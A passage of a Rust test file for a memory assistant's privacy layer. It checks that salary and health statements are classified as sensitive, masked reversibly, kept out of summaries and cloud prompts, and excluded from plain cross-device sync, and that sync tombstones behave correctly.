            "encrypted": true,
            "ciphertextBase64": "AAAA"
        });
        std::fs::write(devices.join("empty-id.jsonl"), format!("{bad_env}\n")).unwrap();
        let mgr_rx = make_manager();
        let rx_rep = CrossDeviceSyncService::new(mgr_rx.clone())
            .sync_now(e2ee_dir.path(), "dev-rx", Some("pass-r5"))
            .unwrap();
        assert_eq!(rx_rep.rejected_invalid_envelopes, 1);
        assert_eq!(rx_rep.imported_memories, 0);

        // P0-09: Peer free-text scope tags are strictly filtered to canonical allowlist on sync import
        let scope_dir = tempdir().unwrap();
        let scope_devs = scope_dir.path().join("devices");
        std::fs::create_dir_all(&scope_devs).unwrap();
        let peer_payload = serde_json::json!({
            "memories": [{
                "id": "peer-free-scope",
                "category": "work",
                "memoryKey": "",
                "content": "Uses Rust workspace",
                "sensitivityTier": "L0",
                "scopeTagsJson": "[\"alice_secret_scope_998877\", \"work\"]",
                "status": "active",
                "revision": 1,
                "createdAtUtc": "2026-06-01T00:00:00Z",
                "updatedAtUtc": "2026-06-01T00:00:00Z",
                "validFromUtc": "2026-06-01T00:00:00Z"
            }],
            "reminders": [],
            "threads": [],
            "messages": []
        });
        let scope_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-scope",
            "deviceName": "PeerScope",
            "exportedAtUtc": "2026-06-01T00:00:00Z",
            "seq": 1,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": peer_payload.to_string()
        });
        std::fs::write(
            scope_devs.join("peer-scope.jsonl"),
            format!("{scope_env}\n"),
        )
        .unwrap();
        CrossDeviceSyncService::new(mgr_rx.clone())
            .sync_now(scope_dir.path(), "dev-rx-scope", None)
            .unwrap();
        let imported = mgr_rx
            .db()
            .get_memory_by_id("peer-free-scope")
            .unwrap()
            .unwrap();
        assert_eq!(imported.scope_tags, r#"["work"]"#);
        assert!(!imported.scope_tags.contains("alice_secret_scope_998877"));
    }

    #[test]
    fn v811_r6_p0_01_prefix_before_keyword_no_token_stealing_and_newline_salary() {
        for (input, forbidden, preserved) in [
            (
                "Salary 35000 USD 42000",
                vec!["35000", "42000"],
                vec!["Salary"],
            ),
            (
                "Salary 35000 USD 42000 EUR 500 £250",
                vec!["35000", "42000", "500", "250"],
                vec!["Salary"],
            ),
            ("In 2026 USD 42000", vec!["42000"], vec!["2026"]),
            ("In 2026 $42000", vec!["42000"], vec!["2026"]),
            ("In 2026 EUR 500 to 700", vec!["500", "700"], vec!["2026"]),
            ("Room 500 £250", vec!["250"], vec!["Room 500"]),
            ("My salary:\n42000", vec!["42000"], vec!["My salary:"]),
            ("My salary:\r\n  42000", vec!["42000"], vec!["My salary:"]),
            (
                "月薪 35000元 到 45000",
                vec!["35000", "45000"],
                vec!["月薪"],
            ),
            ("本次到账12500元", vec!["12500"], vec!["本次到账"]),
        ] {
            let cls = PrivacySensitivityClassifier::classify(input, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{input}'"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            for bad in &forbidden {
                assert!(
                    !scrubbed.contains(bad),
                    "Scrubbed '{input}' leaked '{bad}': {scrubbed}"
                );
            }
            for keep in &preserved {
                assert!(
                    scrubbed.contains(keep),
                    "Scrubbed '{input}' lost '{keep}': {scrubbed}"
                );
            }
            assert_eq!(
                map.restore(&scrubbed),
                aemeath_core::collapse_horizontal_whitespace(input)
            );

            let summary = ReversiblePseudonymizer::build_safe_search_summary(input, &cls.scopes);
            for bad in &forbidden {
                assert!(
                    !summary.contains(bad),
                    "Summary for '{input}' leaked '{bad}': {summary}"
                );
            }
        }

        // Defense-in-depth: build_safe_search_summary filters raw scopes through canonical allowlist
        let filtered_summary = ReversiblePseudonymizer::build_safe_search_summary(
            "Salary 35000 USD 42000",
            &["finance".to_string(), "orchidmarker".to_string()],
        );
        assert!(filtered_summary.starts_with("[finance]"));
        for bad in ["orchidmarker", "35000", "42000"] {
            assert!(
                !filtered_summary.contains(bad),
                "Filtered summary leaked '{bad}': {filtered_summary}"
            );
        }
    }

    #[test]
    fn v811_r7_p0_01_p0_02_pay_range_tail_no_steal_asthma_l2_and_plain_sync_gate() {
        // 1. P0-01 / P0-05 / P0-06: "pay is 9500" -> L2 + finance scope + masked + blocked from plain sync;
        //    "pay attention" / "pay for lunch" stay L0!
        for benign in ["pay attention", "pay attention to details", "pay for lunch"] {
            let cls = PrivacySensitivityClassifier::classify(benign, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L0General,
                "Expected L0 for benign '{benign}'"
            );
        }
        for pay_text in ["pay is 9500", "My pay:\n9500", "pay around USD 9500"] {
            let cls = PrivacySensitivityClassifier::classify(pay_text, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{pay_text}'"
            );
            assert!(
                cls.scopes.iter().any(|s| s == "finance"),
                "Expected finance scope for '{pay_text}': {:?}",
                cls.scopes
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(pay_text, &mut map);
            assert!(!scrubbed.contains("9500"), "Leaked 9500 in '{scrubbed}'");
            assert_eq!(map.restore(&scrubbed), pay_text);
            let summary = ReversiblePseudonymizer::build_safe_search_summary(pay_text, &cls.scopes);
            assert!(
                !summary.contains("9500"),
                "Leaked 9500 in summary '{summary}'"
            );
        }

        // Plain sync MUST NOT export "pay is 9500" even if forcibly inserted as L0
        let mgr = make_manager();
        let plain_dir = tempdir().unwrap();
        let forced_pay = CanonicalMemoryItem {
            id: "forced-pay-l0".into(),
            category: "fact".into(),
            content: "pay is 9500".into(),
            sensitivity_tier: "L0".into(),
            scope_tags: r#"["general"]"#.into(),
            status: "active".into(),
            revision: 1,
            created_at_utc: "2026-06-01T00:00:00Z".into(),
            updated_at_utc: "2026-06-01T00:00:00Z".into(),
            valid_from_utc: "2026-06-01T00:00:00Z".into(),
            ..Default::default()
        };
        mgr.db().upsert_memory_item(&forced_pay).unwrap();
        CrossDeviceSyncService::new(mgr)
            .sync_now(plain_dir.path(), "dev-pay-gate", None)
            .unwrap();
        let env_raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-pay-gate.jsonl"))
                .unwrap();
        let env_json: serde_json::Value = serde_json::from_str(env_raw.trim()).unwrap();
        let payload_json: serde_json::Value =
            serde_json::from_str(env_json["payloadJson"].as_str().unwrap()).unwrap();
        assert!(
            payload_json["memories"]
                .as_array()
                .unwrap()
                .iter()
                .all(|m| m["id"].as_str() != Some("forced-pay-l0")),
            "Plain sync MUST exclude 'pay is 9500'"
        );

        // 2. P0-01: Adjacent ranges MUST NOT steal the following amount's leading currency code or symbol
        for (input, forbidden) in [
            ("EUR 500 to 700 USD 42000", vec!["500", "700", "42000"]),
            ("EUR 500 to 700 EUR 800", vec!["500", "700", "800"]),
            ("EUR 500 to 700 £250", vec!["500", "700", "250"]),
            ("$500 to 700 £250", vec!["500", "700", "250"]),
            ("500 EUR to 700 USD 42000", vec!["500", "700", "42000"]),
            (
                "Salary 35000 to 42000 USD 50000",
                vec!["35000", "42000", "50000"],
            ),
        ] {
            let cls = PrivacySensitivityClassifier::classify(input, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "{input}"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            for bad in &forbidden {
                assert!(
                    !scrubbed.contains(bad),
                    "Pseudonymize leaked '{bad}' for '{input}': {scrubbed}"
                );
            }
            assert_eq!(map.restore(&scrubbed), input);
            let summary = ReversiblePseudonymizer::build_safe_search_summary(input, &cls.scopes);
            let v10_scrub = aemeath_core::scrub_search_summary_for_v10(input);
            for bad in &forbidden {
                assert!(!summary.contains(bad), "Summary leaked '{bad}': {summary}");
                assert!(
                    !v10_scrub.contains(bad),
                    "v10 scrub leaked '{bad}': {v10_scrub}"
                );
            }
        }

        // 3. P0-02: Chronic health conditions classify L2 + health scope in Rust (matching C# & Python)
        for health_text in [
            "我有哮喘",
            "我有糖尿病",
            "我有高血压",
            "我经常失眠",
            "I have asthma",
            "I have diabetes",
            "I have hypertension",
            "I struggle with insomnia",
        ] {
            let cls = PrivacySensitivityClassifier::classify(health_text, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{health_text}'"
            );
            assert!(
                cls.scopes.iter().any(|s| s == "health"),
                "Expected health scope for '{health_text}': {:?}",
                cls.scopes
            );
        }
    }

    #[test]
    fn v811_r8_p0_01_p0_06_p0_09_p1_04_dash_pay_double_newline_adjacent_usd_secondary_amount_and_weak_tombstone_same_snapshot(
    ) {
        // 1. P0-01 / P0-06: "My pay - 9500" -> L2 + finance + masked + excluded from plain sync;
        //    double-newline "My pay:\n\n9500" stays L0 (single-newline parity with C# & Python).
        for dash_pay in [
            "My pay - 9500",
            "My pay – 9500",
            "My pay ~ 9500",
            "预算 - 9500",
        ] {
            let cls = PrivacySensitivityClassifier::classify(dash_pay, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{dash_pay}'"
            );
            assert!(cls.scopes.iter().any(|s| s == "finance"), "{dash_pay}");
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(dash_pay, &mut map);
            assert!(!scrubbed.contains("9500"), "{scrubbed}");
            assert_eq!(map.restore(&scrubbed), dash_pay);
        }
        let double_nl = PrivacySensitivityClassifier::classify("My pay:\n\n9500", "fact");
        assert_eq!(
            double_nl.tier,
            MemorySensitivityTier::L0General,
            "Double newline MUST NOT cross paragraph boundary"
        );

        let mgr_plain = make_manager();
        let plain_dir = tempdir().unwrap();
        mgr_plain
            .db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "forced-dash-pay".into(),
                category: "fact".into(),
                content: "My pay - 9500".into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["general"]"#.into(),
                status: "active".into(),
                revision: 1,
                created_at_utc: "2026-06-01T00:00:00Z".into(),
                updated_at_utc: "2026-06-01T00:00:00Z".into(),
                valid_from_utc: "2026-06-01T00:00:00Z".into(),
                ..Default::default()
            })
            .unwrap();
        CrossDeviceSyncService::new(mgr_plain)
            .sync_now(plain_dir.path(), "dev-r8-plain", None)
            .unwrap();
        let plain_env_raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-r8-plain.jsonl"))
                .unwrap();
        let plain_env: serde_json::Value = serde_json::from_str(plain_env_raw.trim()).unwrap();
        let plain_payload: serde_json::Value =
            serde_json::from_str(plain_env["payloadJson"].as_str().unwrap()).unwrap();
        assert!(plain_payload["memories"]
            .as_array()
            .unwrap()
            .iter()
            .all(|m| m["id"].as_str() != Some("forced-dash-pay")));

        // 2. Tightly adjacent "EUR 500 to 700USD 42000" and secondary finance amount "My pay is 9500 (previously 8200)"
        for (input, forbidden, keep_date) in [
            ("EUR 500 to 700USD 42000", vec!["500", "700", "42000"], None),
            (
                "My pay is 9500 (previously 8200)",
                vec!["9500", "8200"],
                None,
            ),
            (
                "My budget is 9500 (previously 8200) since 2026-12-06",
                vec!["9500", "8200"],
                Some("2026-12-06"),
            ),
        ] {
            let cls = PrivacySensitivityClassifier::classify(input, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "{input}"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            let summary = ReversiblePseudonymizer::build_safe_search_summary(input, &cls.scopes);
            for bad in &forbidden {
                assert!(
                    !scrubbed.contains(bad),
                    "scrubbed leaked '{bad}': {scrubbed}"
                );
                assert!(!summary.contains(bad), "summary leaked '{bad}': {summary}");
            }
            if let Some(dt) = keep_date {
                assert!(scrubbed.contains(dt), "lost date {dt}: {scrubbed}");
                assert!(summary.contains(dt), "summary lost date {dt}: {summary}");
            }
            assert_eq!(map.restore(&scrubbed), input);
        }

        // 3. P1-04: Weak tombstone (`preventRelearn: false`) with contentHash in SAME snapshot MUST NOT block
        //    legitimate different-ID re-learning, MUST clear stored memory_items.content_hash while keeping
        //    pending_sidecar_deletes hash, and MUST still block same-ID resurrection!
        //    Meanwhile a STRONG tombstone (`preventRelearn: true`) in the same snapshot MUST block re-learning!
        let sync_dir = tempdir().unwrap();
        let dev_dir = sync_dir.path().join("devices");
        std::fs::create_dir_all(&dev_dir).unwrap();
        let mgr_rx = make_manager();

        // Pre-seed a known local active row for known-ID weak tombstone testing
        let known_text = "Team holds Tuesday architecture sync";
        let known_hash = aemeath_core::compute_normalized_content_hash(known_text);
        mgr_rx
            .db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "known-weak-old".into(),
                category: "work".into(),
                content: known_text.into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["work"]"#.into(),
                status: "active".into(),
                revision: 1,
                content_hash: known_hash.clone(),
                created_at_utc: "2026-06-01T00:00:00Z".into(),
                updated_at_utc: "2026-06-01T00:00:00Z".into(),
                valid_from_utc: "2026-06-01T00:00:00Z".into(),
                ..Default::default()
            })
            .unwrap();

        let unknown_text = "Team uses weekly release checklists";
        let unknown_hash = aemeath_core::compute_normalized_content_hash(unknown_text);
        let strong_text = "Team retired old staging cluster";
        let strong_hash = aemeath_core::compute_normalized_content_hash(strong_text);

        let peer_payload = serde_json::json!({
            "memories": [
                {
                    "id": "unknown-weak-old",
                    "category": "work",
                    "memoryKey": "",
                    "content": "",
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[]",
                    "status": "forgotten",
                    "preventRelearn": false,
                    "contentHash": unknown_hash,
                    "revision": 2,
                    "createdAtUtc": "2026-06-01T00:00:00Z",
                    "updatedAtUtc": "2026-06-02T00:00:00Z",
                    "validFromUtc": "2026-06-01T00:00:00Z"
                },
                {
                    "id": "unknown-relearn-new",
                    "category": "work",
                    "memoryKey": "",
                    "content": unknown_text,
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[\"work\"]",
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": unknown_hash,
                    "revision": 1,
                    "createdAtUtc": "2026-06-03T00:00:00Z",
                    "updatedAtUtc": "2026-06-03T00:00:00Z",
                    "validFromUtc": "2026-06-03T00:00:00Z"
                },
                {
                    "id": "known-weak-old",
                    "category": "work",
                    "memoryKey": "",
                    "content": "",
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[]",
                    "status": "forgotten",
                    "preventRelearn": false,
                    "contentHash": known_hash,
                    "revision": 2,
                    "createdAtUtc": "2026-06-01T00:00:00Z",
                    "updatedAtUtc": "2026-06-02T00:00:00Z",
                    "validFromUtc": "2026-06-01T00:00:00Z"
                },
                {
                    "id": "known-relearn-new",
                    "category": "work",
                    "memoryKey": "",
                    "content": known_text,
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[\"work\"]",
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": known_hash,
                    "revision": 1,
                    "createdAtUtc": "2026-06-03T00:00:00Z",
                    "updatedAtUtc": "2026-06-03T00:00:00Z",
                    "validFromUtc": "2026-06-03T00:00:00Z"
                },
                {
                    "id": "strong-tomb-old",
                    "category": "work",
                    "memoryKey": "",
                    "content": "",
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[]",
                    "status": "forgotten",
                    "preventRelearn": true,
                    "contentHash": strong_hash,
                    "revision": 2,
                    "createdAtUtc": "2026-06-01T00:00:00Z",
                    "updatedAtUtc": "2026-06-02T00:00:00Z",
                    "validFromUtc": "2026-06-01T00:00:00Z"
                },
                {
                    "id": "strong-relearn-blocked",
                    "category": "work",
                    "memoryKey": "",
                    "content": strong_text,
                    "sensitivityTier": "L0",
                    "scopeTagsJson": "[\"work\"]",
                    "status": "active",
                    "preventRelearn": false,
                    "contentHash": strong_hash,
                    "revision": 1,
                    "createdAtUtc": "2026-06-03T00:00:00Z",
                    "updatedAtUtc": "2026-06-03T00:00:00Z",
                    "validFromUtc": "2026-06-03T00:00:00Z"
                }
            ],
            "reminders": [],
            "threads": [],
            "messages": []
        });
        let env1 = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-r8-tomb",
            "deviceName": "PeerR8",
            "exportedAtUtc": "2026-06-03T00:00:00Z",
            "seq": 1,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": peer_payload.to_string()
        });
        std::fs::write(dev_dir.join("peer-r8-tomb.jsonl"), format!("{env1}\n")).unwrap();
        CrossDeviceSyncService::new(mgr_rx.clone())
            .sync_now(sync_dir.path(), "dev-r8-rx", None)
            .unwrap();

        // Unknown weak tombstone stored with empty content_hash, Sidecar delete queued with hash, new ID imported!
        let unk_tomb = mgr_rx
            .db()
            .get_memory_by_id("unknown-weak-old")
            .unwrap()
            .unwrap();
        assert_eq!(unk_tomb.status, "forgotten");
        assert!(!unk_tomb.prevent_relearn);
        assert!(unk_tomb.content_hash.is_empty());
        let sidecar_q = mgr_rx.db().list_pending_sidecar_deletes(20).unwrap();
        assert!(sidecar_q
            .iter()
            .any(|d| d.memory_id == "unknown-weak-old" && d.content_hash == unknown_hash));

        let unk_relearned = mgr_rx
            .db()
            .get_memory_by_id("unknown-relearn-new")
            .unwrap()
            .expect("Different-ID re-learn MUST NOT be dropped by unknown weak tombstone!");
        assert_eq!(unk_relearned.status, "active");

        let known_tomb = mgr_rx
            .db()
            .get_memory_by_id("known-weak-old")
            .unwrap()
            .unwrap();
        assert_eq!(known_tomb.status, "forgotten");
        assert!(!known_tomb.prevent_relearn);
        assert!(known_tomb.content_hash.is_empty());
        let known_relearned = mgr_rx
            .db()
            .get_memory_by_id("known-relearn-new")
            .unwrap()
            .expect("Different-ID re-learn MUST NOT be dropped by known weak tombstone!");
        assert_eq!(known_relearned.status, "active");

        // Strong tombstone MUST still block different-ID re-learning!
        assert!(
            mgr_rx
                .db()
                .get_memory_by_id("strong-relearn-blocked")
                .unwrap()
                .is_none(),
            "Strong tombstone MUST block different-ID re-learning!"
        );

        // Follow-up snapshot attempting same-ID resurrection of unknown-weak-old MUST stay forgotten!
        let stale_payload = serde_json::json!({
            "memories": [{
                "id": "unknown-weak-old",
                "category": "work",
                "memoryKey": "",
                "content": unknown_text,
                "sensitivityTier": "L0",
                "scopeTagsJson": "[\"work\"]",
                "status": "active",
                "revision": 99,
                "createdAtUtc": "2026-06-01T00:00:00Z",
                "updatedAtUtc": "2026-06-09T00:00:00Z",
                "validFromUtc": "2026-06-01T00:00:00Z"
            }],
            "reminders": [],
            "threads": [],
            "messages": []
        });
        let env2 = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-r8-stale",
            "deviceName": "PeerStale",
            "exportedAtUtc": "2026-06-09T00:00:00Z",
            "seq": 1,
            "envelopeAadVersion": 1,
            "encrypted": false,
            "payloadJson": stale_payload.to_string()
        });
        std::fs::write(dev_dir.join("peer-r8-stale.jsonl"), format!("{env2}\n")).unwrap();
        CrossDeviceSyncService::new(mgr_rx.clone())
            .sync_now(sync_dir.path(), "dev-r8-rx", None)
            .unwrap();
        assert_eq!(
            mgr_rx
                .db()
                .get_memory_by_id("unknown-weak-old")
                .unwrap()
                .unwrap()
                .status,
            "forgotten",
            "Same-ID resurrection MUST remain blocked by weak tombstone!"
        );
    }

    #[test]
    fn v811_r9_p0_01_p0_05_p0_06_p0_09_original_finance_context_summary_preservation_and_3way_union_parity(
    ) {
        // 1. P0-01: "My pay is USD 9500 (previously 8200)" evaluates finance-keyword context on ORIGINAL text
        //    BEFORE AMOUNT_PREFIX_CODE_RE replaces USD 9500, masking BOTH 9500 and 8200 in pseudonymize & summary!
        for input in [
            "My pay is USD 9500 (previously 8200)",
            "My budget is $9500 (previously 8200)",
            "My pay ～ USD 9500 (previously 8200)",
        ] {
            let cls = PrivacySensitivityClassifier::classify(input, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "{input}"
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            let summary = ReversiblePseudonymizer::build_safe_search_summary(input, &cls.scopes);
            for bad in ["9500", "8200"] {
                assert!(
                    !scrubbed.contains(bad),
                    "scrubbed leaked '{bad}': {scrubbed}"
                );
                assert!(!summary.contains(bad), "summary leaked '{bad}': {summary}");
            }
            assert_eq!(map.restore(&scrubbed), input);
        }

        // 2. P0-01 anti-over-redaction: "In 2026 USD 42000" keeps "2026" and "Room 500 £250" keeps "Room 500"
        //    in BOTH pseudonymize AND build_safe_search_summary!
        for (input, forbidden, kept) in [
            ("In 2026 USD 42000", "42000", "2026"),
            ("Room 500 £250", "250", "Room 500"),
        ] {
            let cls = PrivacySensitivityClassifier::classify(input, "fact");
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(input, &mut map);
            let summary = ReversiblePseudonymizer::build_safe_search_summary(input, &cls.scopes);
            assert!(!scrubbed.contains(forbidden), "{scrubbed}");
            assert!(
                scrubbed.contains(kept),
                "scrubbed lost '{kept}': {scrubbed}"
            );
            assert!(!summary.contains(forbidden), "{summary}");
            assert!(summary.contains(kept), "summary lost '{kept}': {summary}");
            assert_eq!(map.restore(&scrubbed), input);
        }

        // 3. P0-05 / P0-06 exact 3-way Health & Finance union parity
        for health_input in [
            "I had surgery",
            "我有偏头痛病史",
            "I have a medical condition",
            "I suffer from chronic pain",
            "I see a therapist for anxiety",
            "我有心脏病和低血压",
            "痛经很严重",
        ] {
            let cls = PrivacySensitivityClassifier::classify(health_input, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{health_input}'"
            );
            assert!(
                cls.scopes.iter().any(|s| s == "health"),
                "Expected health scope for '{health_input}': {:?}",
                cls.scopes
            );
        }

        for fin_input in [
            "预算至9500",
            "预算到9500",
            "预算大约是 9500",
            "My pay ～ 9500",
            "My pay：9500",
            "My pay ≈ 9500",
            "My pay approx. 9500",
        ] {
            let cls = PrivacySensitivityClassifier::classify(fin_input, "fact");
            assert_eq!(
                cls.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{fin_input}'"
            );
            assert!(
                cls.scopes.iter().any(|s| s == "finance"),
                "Expected finance scope for '{fin_input}': {:?}",
                cls.scopes
            );
            let mut map = PseudonymMap::default();
            let scrubbed = ReversiblePseudonymizer::pseudonymize(fin_input, &mut map);
            assert!(!scrubbed.contains("9500"), "Leaked 9500 in '{scrubbed}'");
            assert_eq!(map.restore(&scrubbed), fin_input);
        }

        // Plain sync MUST exclude "预算至9500", "My pay ～ 9500", and "I had surgery"
        let mgr_plain = make_manager();
        let plain_dir = tempdir().unwrap();
        for (id, text) in [
            ("r9-budget-to", "预算至9500"),
            ("r9-pay-tilde", "My pay ～ 9500"),
            ("r9-surgery", "I had surgery"),
        ] {
            mgr_plain
                .db()
                .upsert_memory_item(&CanonicalMemoryItem {
                    id: id.into(),
                    category: "fact".into(),
                    content: text.into(),
                    sensitivity_tier: "L0".into(),
                    scope_tags: r#"["general"]"#.into(),
                    status: "active".into(),
                    revision: 1,
                    created_at_utc: "2026-06-01T00:00:00Z".into(),
                    updated_at_utc: "2026-06-01T00:00:00Z".into(),
                    valid_from_utc: "2026-06-01T00:00:00Z".into(),
                    ..Default::default()
                })
                .unwrap();
        }
        CrossDeviceSyncService::new(mgr_plain)
            .sync_now(plain_dir.path(), "dev-r9-plain", None)
            .unwrap();
        let raw =
            std::fs::read_to_string(plain_dir.path().join("devices").join("dev-r9-plain.jsonl"))
                .unwrap();
        let env: serde_json::Value = serde_json::from_str(raw.trim()).unwrap();
        let payload: serde_json::Value =
            serde_json::from_str(env["payloadJson"].as_str().unwrap()).unwrap();
        assert!(payload["memories"].as_array().unwrap().is_empty());

        // EN_NAME_RE MUST NOT swallow newlines across lines
        let mut name_map = PseudonymMap::default();
        let name_scrubbed =
            ReversiblePseudonymizer::pseudonymize("My name is Alice\nSmith", &mut name_map);
        assert_eq!(name_scrubbed.lines().count(), 2);
        assert!(name_scrubbed.ends_with("\nSmith"));
        assert_eq!(name_map.restore(&name_scrubbed), "My name is Alice\nSmith");
    }

    #[test]
    fn v811_r10_p0_01_p0_05_p0_06_p0_09_raw_plaintext_phone_fullwidth_digits_4spaces_and_health_scope(
    ) {
        // 1. P0-01: 10-digit USD amount ("My pay is USD 1000000000 (previously 8200)") evaluates finance context
        //    on RAW plaintext BEFORE INTL_PHONE_RE runs, masking BOTH 1000000000 AND 8200 in cloud egress & summary!
        let ten_digit = "My pay is USD 1000000000 (previously 8200)";
        let cls10 = PrivacySensitivityClassifier::classify(ten_digit, "fact");
        assert_eq!(cls10.tier, MemorySensitivityTier::L2SensitivePrivate);
        assert!(cls10.scopes.iter().any(|s| s == "finance"));
        let mut map10 = PseudonymMap::default();
        let scrubbed10 = ReversiblePseudonymizer::pseudonymize(ten_digit, &mut map10);
        for bad in ["1000000000", "8200"] {
            assert!(
                !scrubbed10.contains(bad),
                "scrubbed leaked '{bad}': {scrubbed10}"
            );
        }
        assert_eq!(map10.restore(&scrubbed10), ten_digit);
        let sum10 = ReversiblePseudonymizer::build_safe_search_summary(ten_digit, &cls10.scopes);
        for bad in ["1000000000", "8200"] {
            assert!(!sum10.contains(bad), "summary leaked '{bad}': {sum10}");
        }

        // Verify real Option B cloud prompt egress via ContextualIntegrityGate::prepare_memories_for_egress
        let mgr_cloud = make_manager();
        let saved10 = mgr_cloud
            .add_or_evolve_memory(ten_digit, "fact", "semantic", "", None, "user", 0.9, 0.8)
            .unwrap()
            .expect("Expected saved L2 memory");
        let block = ContextualIntegrityGate::format_for_destination(
            &[saved10],
            MemoryEgressDestination::CloudLlm,
            Some(mgr_cloud.crypto()),
            Some(&["finance".to_string()]),
            false,
            &[],
        );
        for bad in ["1000000000", "8200"] {
            assert!(
                !block.prompt_text.contains(bad),
                "Cloud prompt leaked '{bad}': {}",
                block.prompt_text
            );
        }

        // 2. P0-01: Fullwidth digits ("My pay ～ ９５００ (previously ８２００)") are NEVER skipped by is_ascii_digit()!
        let fw_text = "My pay ～ ９５００ (previously ８２００)";
        let cls_fw = PrivacySensitivityClassifier::classify(fw_text, "fact");
        assert_eq!(cls_fw.tier, MemorySensitivityTier::L2SensitivePrivate);
        assert!(cls_fw.scopes.iter().any(|s| s == "finance"));
        let mut map_fw = PseudonymMap::default();
        let scrubbed_fw = ReversiblePseudonymizer::pseudonymize(fw_text, &mut map_fw);
        for bad in ["９５００", "８２００"] {
            assert!(
                !scrubbed_fw.contains(bad),
                "fw scrubbed leaked '{bad}': {scrubbed_fw}"
            );
        }
        assert_eq!(map_fw.restore(&scrubbed_fw), fw_text);
        let sum_fw = ReversiblePseudonymizer::build_safe_search_summary(fw_text, &cls_fw.scopes);
        for bad in ["９５００", "８２００"] {
            assert!(!sum_fw.contains(bad), "fw summary leaked '{bad}': {sum_fw}");
        }

        // 3. P0-05 / P0-06: 4+ spaces ("My pay    ～ 9500 (previously 8200)") normalized by O(N) horizontal collapse
        //    classifies L2 + finance, masks both 9500 and 8200, and is blocked from plain sync!
        let four_spaces = "My pay    ～ 9500 (previously 8200)";
        let cls_sp = PrivacySensitivityClassifier::classify(four_spaces, "fact");
        assert_eq!(cls_sp.tier, MemorySensitivityTier::L2SensitivePrivate);
        assert!(cls_sp.scopes.iter().any(|s| s == "finance"));
        let mut map_sp = PseudonymMap::default();
        let scrubbed_sp = ReversiblePseudonymizer::pseudonymize(four_spaces, &mut map_sp);
        for bad in ["9500", "8200"] {
            assert!(
                !scrubbed_sp.contains(bad),
                "4-space scrubbed leaked '{bad}': {scrubbed_sp}"
            );
        }
        assert_eq!(
            map_sp.restore(&scrubbed_sp),
            aemeath_core::collapse_horizontal_whitespace(four_spaces)
        );
        let sum_sp =
            ReversiblePseudonymizer::build_safe_search_summary(four_spaces, &cls_sp.scopes);
        for bad in ["9500", "8200"] {
            assert!(
                !sum_sp.contains(bad),
                "4-space summary leaked '{bad}': {sum_sp}"
            );
        }

        // Pre-Astra R10 parity: CJK fullwidth space (\u{3000}) and NBSP (\u{00A0}) + multi-space USD/names
        for (ws_input, forbidden) in [
            (
                "My pay\u{3000}～ 9500 (previously 8200)",
                vec!["9500", "8200"],
            ),
            ("My pay\u{00A0}～ 9500", vec!["9500"]),
            ("USD    42000", vec!["42000"]),
            ("USD\u{3000}42000", vec!["42000"]),
        ] {
            let cls_ws = PrivacySensitivityClassifier::classify(ws_input, "fact");
            assert_eq!(
                cls_ws.tier,
                MemorySensitivityTier::L2SensitivePrivate,
                "Expected L2 for '{ws_input}'"
            );
            assert!(
                cls_ws.scopes.iter().any(|s| s == "finance"),
                "Expected finance scope for '{ws_input}': {:?}",
                cls_ws.scopes
            );
            let mut map_ws = PseudonymMap::default();
            let scrubbed_ws = ReversiblePseudonymizer::pseudonymize(ws_input, &mut map_ws);
            let sum_ws =
                ReversiblePseudonymizer::build_safe_search_summary(ws_input, &cls_ws.scopes);
            let v10_ws =
                aemeath_core::scrub_search_summary_for_v10_with_scopes(ws_input, &cls_ws.scopes);
            for bad in &forbidden {
                assert!(
                    !scrubbed_ws.contains(bad),
                    "ws scrubbed leaked '{bad}': {scrubbed_ws}"
                );
                assert!(!sum_ws.contains(bad), "ws summary leaked '{bad}': {sum_ws}");
                assert!(!v10_ws.contains(bad), "ws v10 leaked '{bad}': {v10_ws}");
            }
        }
        for name_input in ["My name    is    Alice Chen", "My name is: Alice Smith"] {
            let mut map_nm = PseudonymMap::default();
            let scrubbed_nm = ReversiblePseudonymizer::pseudonymize(name_input, &mut map_nm);
            assert!(
                !scrubbed_nm.contains("Alice"),
